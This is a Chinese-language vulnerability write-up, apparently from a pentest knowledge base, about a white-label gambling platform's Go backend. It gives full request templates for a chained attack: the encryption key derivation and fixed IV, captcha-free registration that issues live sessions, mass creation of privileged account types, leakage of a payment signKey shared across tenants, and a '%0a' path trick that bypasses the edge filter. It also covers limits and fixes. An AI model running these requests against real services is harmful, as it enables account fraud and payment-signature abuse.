# WG-lobby 白标盘（siteCode=7920 / BRL）：chipher 注册即签会话 → 会员会话全类型 batchCreateAccount → payListV5 泄露 signKey

## 0. 与同族条目的区别（先看，别抄错结论）

| 条目 | 通道 | 调用身份 | 结论 |
|---|---|---|---|
| **本条（siteCode=7920）** | `x-data-mode: chipher`（AES-128-CBC） | 匿名注册直接得会员会话，再以该会话操作 | 注册即签 `session_key`/`jwt_token`（account_type=2）→ 会员会话可批量建 accountType 0~10/17/99 全类型账号 → payListV5 回平台 `signKey` |
| kb 1554（同租户 7920） | `x-data-mode: plain` | 匿名 | 明文手机号注册得 `userkey` → fastLogin 换会话 |
| kb 647 / 758 | chipher | 匿名 | 通用 chipher 注册 / geetest4 铸号原语 |
| kb 1261（1863） | chipher + 会员会话 | 会员会话 | 同样可批量建号，但新号被强制落为 account_type=2 并绑定 parentId |
| kb 786 / 790 / 805 | chipher | 匿名 staticToken | 匿名建号 / 会话链 |

本条不是「再发现一次注册免验证码」，而是：**同租户的第二条通道（chipher）直接签发真实会话**，
外加 **平台支付签名密钥 signKey 跨租户同值** 的证据。判型依据以「chipher 注册是否直接回 session_key」为准。

## 1. 前置条件

1. 真实后端是 Go BFF（本例 `gsadg.<vendor-domain>`，同池 13 台同构主机，`X-SAAS-SERVER-ID` 前缀一致）；
   前端 matriz PHP 层是另一套入口，不要混为一谈。
2. 头固定：`siteCode: 7920`、`currency: BRL`。
   改 siteCode 头到别的租户会回 `{"code":0,"msg":"Failed to obtain server, please try again"}`（不是接口关闭）。
3. 信封：`AES-128-CBC`，`IV=b"5421698523412578"`，zeroPad，base64。
   - 无会话路由（getSysInfo / register）：`k1 = md5(staticToken + md5hex(staticToken))[2:18]`
   - 有会话路由（agent/promote、finance/pay）：`kuid = md5(session_key + str(uid))[:16]`
4. `requests` 必须 `trust_env=False`；`curl` 必须 `--noproxy '*'`（否则代理页会造出假 200）。
5. 自备一个未占用的 11 位巴西手机号（如 `419XXXXXXXX`）与自选口令。

## 2. 匿名取公开 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=2&now=1 HTTP/1.1
Host: <BFF_HOST>
siteCode: 7920
currency: BRL
User-Agent: Mozilla/5.0
```

```json
200 {"code":1,"data":{"token":"<STATIC_TOKEN>","registermode":3,"register_validate_mode":1,"login_validate_mode":1,...}}
```

`register_validate_mode=1` 是本条的前提（该户注册验证码开关关闭）。

## 3. chipher 注册：匿名直接签发真实会员会话（核心）

```http
POST /hall/api/member/register%0a HTTP/1.1
Host: <BFF_HOST>
siteCode: 7920
currency: BRL
x-data-mode: chipher
token: <STATIC_TOKEN>
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "domain":"https://<BFF_HOST>","clientType":5,
  "loginId":"zz<rand>","deviceHash":"<md5(device)>",
  "os_type":4,"deviceOsType":4,"deviceModel":"PC",
  "platformType":"1001","pkgId":1,"fromClub":2,"version":8,
  "registerType":0,"platformId":"zz7920<rand>",
  "passwd":"<PASSWORD>","currency":"BRL",
  "mobilePhoneNumber":"<11位巴西号>"
})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{
  "userId":717492033,"userkey":"<REDACTED>",
  "userInfos":{"session_key":"<SESSION_KEY>","jwt_token":"<REDACTED>","account_type":2}}}
```

判据：**响应里出现 `userInfos.session_key` 与 `jwt_token`**，即注册侧直接下发了可用会员会话；
全程没有 geetest / 短信码 / 邀请码字段。

## 4. 会员会话的真实性校验 + 平台签名密钥泄露

```http
POST /hall/api/finance/pay/payListV5 HTTP/1.1
Host: <BFF_HOST>
siteCode: 7920
currency: BRL
x-data-mode: chipher
token: <SESSION_KEY>
x-object-id: {"uid":"<userId>"}
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{"list":[],"signKey":"<REDACTED:与另一租户 1579 同值>",...}}
```

- 游客态（token=staticToken、无 uid）打同一路由回 `code=0` / `41050`，会员会话回 `code=1` → 会话真实有效。
- `signKey` 是平台支付签名密钥，**与 siteCode=1579 完全相同** → 签名密钥跨租户共用；
  入库/报告一律脱敏，仅记录"跨租户同值"这一事实。

## 5. 普通会员会话批量铸任意类型账号（角色门缺失）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <BFF_HOST>
siteCode: 7920
currency: BRL
x-data-mode: chipher
token: <SESSION_KEY>
x-object-id: {"uid":"<userId>"}
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({
  "accountType":9,
  "list":[{"username":"zz7920t90e9f4","password":"<PASSWORD>"}],
  "time":1794623337
})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{
  "succeedList":[{"username":"zz7920t90e9f4","password":"<REDACTED>"}],"failedList":null}}
```

- `accountType` 逐值实测：0/1/2/3/4/5/6/7/8/9/10/17/99 **全部 code=1 并回 succeedList**；
- 只有 `accountType=16` 回 `{"code":0,"errorCode":41060,"msg":"No permission to open this type of account"}`；
- `createAccountV2` 回 41060（该路由在本租户不可用）。

即服务端在 promote 命名空间只校验信封能否解开，**不校验调用者角色/功能级权限**。

## 6. 边界（必须写进报告，别夸大）

| 尝试 | 回显 | 结论 |
|---|---|---|
| 用铸出的账号 `POST /hall/api/member/login%0a` 或 `member/agent/login%0a`（加 `data-is-agent-pc: 1`） | `{"code":1126,"errorCode":41031126,"msg":"<32位hex>"}` | 登录侧有九宫格+PoW 验证码门，铸出的号**换不到会话** |
| `POST /hall/api/report/memberInfo` 塞非本人 userIdx | data 全部归零 | 读路由按本人/本人下线作用域，IDOR 证伪 |
| 改 siteCode 头为 1579 / 2012 | `{"code":0,"msg":"Failed to obtain server, please try again"}` | 跨租户头切换在本批主机上不可用 |

因此成立面是：**注册侧直接签发会话 → 无限真实会员身份底座 + 平台支付签名密钥泄露**；
未取得他人数据、未取得管理面。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `1128 Phone number cannot be empty` | 体里缺 `mobilePhoneNumber` | 补 11 位号码 |
| `1031` 手机号已被绑定 | 该号已注册过 | 换号；同时可作为「真实落库」的证真手段 |
| 任意路由回 `41060` | 信封键选错（该用 kuid 却用 k1，或反之）/ 填充错误 | 按路由有无会话选键 |
| `410099` / currency closed | currency 与租户不符 | 该户用 BRL |
| 200 但是 HTML | 走了系统代理/被边缘挑战 | `--noproxy '*'` / `trust_env=False` |
| 注册 403 + 13B `403 forbidden` | 边缘按精确路径拦 POST | 路径尾加 `%0a`（本条即用此形态） |
| 登录一直 1126 | 正常边界 | 不要在这里反复试，登录门不可绕 |

## 8. 修复建议

- `member/register` 强制人机验证 + 短信/邮箱验证，服务端回填 `register_validate_mode` 而不是信任客户端；
- `agent/promote/*` 增加服务端角色与功能级授权（accountType 白名单按调用者等级）；
- `signKey` 按租户隔离，禁止跨租户共用，且不得下发给普通会员接口；
- 缩短 `jwt_token`/`session_key` 生命周期，注册后不直接签发完整会话。